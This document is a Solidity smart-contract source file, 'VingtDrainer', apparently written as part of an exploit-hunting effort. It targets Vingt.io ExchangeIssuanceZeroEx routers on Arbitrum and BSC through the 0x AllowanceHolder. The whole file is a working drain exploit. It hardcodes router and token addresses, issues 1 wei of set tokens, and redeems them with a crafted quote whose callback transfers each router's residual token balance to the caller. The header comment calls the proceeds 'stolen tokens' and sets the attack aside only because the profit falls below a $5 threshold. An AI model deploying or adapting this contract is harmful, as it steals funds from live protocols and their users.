// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}
interface IBasicIssuanceModule {
    function issue(address setToken, uint256 quantity, address to) external;
}
interface IExchangeIssuanceZeroEx {
    function redeemExactSetForToken(address setToken, address outputToken, uint256 amountSetToken, uint256 minOutputReceive, bytes[] calldata componentQuotes, address issuanceModule, bool isDebtIssuance) external returns (uint256);
}
interface IAllowanceHolder {
    function transferFrom(address token, address owner, address recipient, uint256 amount) external returns (bool);
}

/// @notice EX-158 helper for Vingt.io ExchangeIssuanceZeroEx -> 0x AllowanceHolder residual drain.
/// NO-GO (gross ~$2.75, net ~$2.07, below $5 threshold). Pulls 1 wei of each component per drain
/// from msg.sender (requires ERC20 approvals to this helper), issues 1 wei SetToken, redeems with
/// a quote that calls AllowanceHolder.exec(..., operator=this, token, routerBalance, target=this,
/// data=callback(...)); callback uses AllowanceHolder.transferFrom to move the router's full
/// residual balance of the target token to recipient (original msg.sender). Stolen tokens go
/// directly to msg.sender; output-token dust is sweepable.
contract VingtDrainer {
    address constant AH = 0x0000000000001fF3684f28c67538d4D072C22734;

    address constant ARB_ROUTER = 0x72A476AB4085228F31562210E9B28D5C21Cb4d2E;
    address constant ARB_BASIC = 0xf376D483f363eA4B2A168EF39Fa5c16f3bc4dfA1;
    address constant ARB_BTX = 0xb63687f201c6497fd176ebC00E93B2E497d56354;
    address constant ARB_ETX = 0x26E3467cf800A6fD1b4A0EdC6857725b566D0b11;
    address constant ARB_USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ARB_WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant ARB_ARB = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant ARB_WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;

    address constant BSC_ROUTER = 0x0d098EA275531eB2C4d82773A48C31524e035E3B;
    address constant BSC_BASIC = 0x375b7d9Ef167ffCA0fCCF6A3258BeE5b25B64B16;
    address constant BSC_SIT = 0xA2a078586DbC8bDf2BFB05C376c87695FFa6128F;
    address constant BSC_BSK = 0xaEE6C5823Fae8a25DcE797c0ade505983c1C08aE;
    address constant BSC_USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant BSC_USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
    address constant BSC_DAI = 0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3;
    address constant BSC_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BSC_ETH = 0x2170Ed0880ac9A755fd29B2688956BD959F933F8;
    address constant BSC_BTCB = 0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;
    address constant BSC_CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;

    event Drained(address indexed token, address indexed router, uint256 amount, address recipient);

    function attackArb() external {
        require(block.chainid == 42161, "not Arbitrum");
        address[] memory btx = new address[](2); btx[0] = ARB_WBTC; btx[1] = ARB_USDC;
        address[] memory etx = new address[](2); etx[0] = ARB_WETH; etx[1] = ARB_USDC;
        _drain(ARB_BASIC, ARB_BTX, btx, ARB_USDC, ARB_WETH, ARB_ROUTER);
        _drain(ARB_BASIC, ARB_ETX, etx, ARB_WBTC, ARB_USDC, ARB_ROUTER);
        _drain(ARB_BASIC, ARB_ETX, etx, ARB_ARB, ARB_USDC, ARB_ROUTER);
    }

    function attackBsc() external {
        require(block.chainid == 56, "not BSC");
        address[] memory sit = new address[](3); sit[0] = BSC_USDT; sit[1] = BSC_USDC; sit[2] = BSC_DAI;
        address[] memory bsk = new address[](4); bsk[0] = BSC_ETH; bsk[1] = BSC_USDT; bsk[2] = BSC_BTCB; bsk[3] = BSC_WBNB;
        _drain(BSC_BASIC, BSC_BSK, bsk, BSC_USDT, BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC, BSC_SIT, sit, BSC_USDC, BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC, BSC_SIT, sit, BSC_DAI, BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC, BSC_SIT, sit, BSC_WBNB, BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC, BSC_SIT, sit, BSC_ETH, BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC, BSC_SIT, sit, BSC_BTCB, BSC_CAKE, BSC_ROUTER);
    }

    function _drain(address basic, address setToken, address[] memory comps, address token, address outputToken, address router) internal {
        uint256 amount = IERC20(token).balanceOf(router);
        require(amount > 0, "zero router balance");
        for (uint256 i; i < comps.length; i++) {
            require(IERC20(comps[i]).transferFrom(msg.sender, address(this), 1), "component pull failed");
            require(IERC20(comps[i]).approve(basic, type(uint256).max), "component approve failed");
        }
        IBasicIssuanceModule(basic).issue(setToken, 1, address(this));
        require(IERC20(setToken).approve(router, type(uint256).max), "set approve failed");
        bytes[] memory quotes = new bytes[](1);
        quotes[0] = abi.encodeWithSignature(
            "exec(address,address,uint256,address,bytes)",
            address(this),
            token,
            amount,
            address(this),
            abi.encodeWithSignature("callback(address,address,address,uint256)", token, router, msg.sender, amount)
        );
        IExchangeIssuanceZeroEx(router).redeemExactSetForToken(setToken, outputToken, 1, 0, quotes, basic, false);
        emit Drained(token, router, amount, msg.sender);
    }

    /// @dev Called by AllowanceHolder during exec; trailing 20-byte ERC2771 suffix is ignored by ABI decoder.
    function callback(address token, address owner, address recipient, uint256 amount) external {
        require(msg.sender == AH, "only AllowanceHolder");
        require(IAllowanceHolder(AH).transferFrom(token, owner, recipient, amount), "transferFrom failed");
    }

    function sweep(address token) external {
        uint256 b = IERC20(token).balanceOf(address(this));
        if (b > 0) require(IERC20(token).transfer(msg.sender, b), "sweep failed");
    }

    receive() external payable {}
}
